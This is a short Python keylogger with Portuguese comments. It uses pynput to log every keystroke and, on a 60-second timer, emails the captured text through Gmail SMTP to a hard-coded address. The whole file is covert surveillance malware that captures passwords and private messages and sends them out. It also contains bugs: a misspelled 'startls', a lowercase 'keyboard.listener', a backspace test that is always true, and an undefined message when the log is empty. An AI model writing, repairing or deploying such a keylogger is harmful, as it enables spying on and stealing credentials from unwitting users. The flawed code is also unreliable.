from pynput import keyboard
import smtplib
from email.mime.text import MIMEText
from threading import Timer

log = ""

#Configurações de e-mail
EMAIL_ORIGEM = "demokeylogger@gmail.com"
EMAIL_DESTINO = "demokeylogger@gmail.com"
SENHA_EMAIL = "xyz"

def enviar_email():
    global log
    if log:
        msg = MIMEText(log)
        msg['SUBJECT'] = "Dados capturados pelo keylogger"
        msg['From'] = EMAIL_ORIGEM
        msg['To']= EMAIL_DESTINO
    try:
        server = smtplib.SMTP("smtp.gmail.com", 587)
        server.startls()
        server.login(EMAIL_ORIGEM, SENHA_EMAIL)
        server.send_message(msg)
        server.quit()
    except Exception as e:
        print ("Erro ao enviar", e)

    log = ""

    #Agendar o envio a cada 60 segundos
    Timer (60, enviar_email).start()

def on_press(key):
    global log
    try:
        log+= key.char
    except AttributeError:
        if key == keyboard.Key.space:
            log +=" "
        elif key == keyboard.Key.enter:
            log += "\n"
        elif keyboard.Key.backspace:
            log +="[<]"
        else:
            pass #Ignorar control, shift, etc...

#Inicia o keylogger e o envio automático
with keyboard.listener(on_press=on_press) as listener:
    enviar_email()
    listener.join()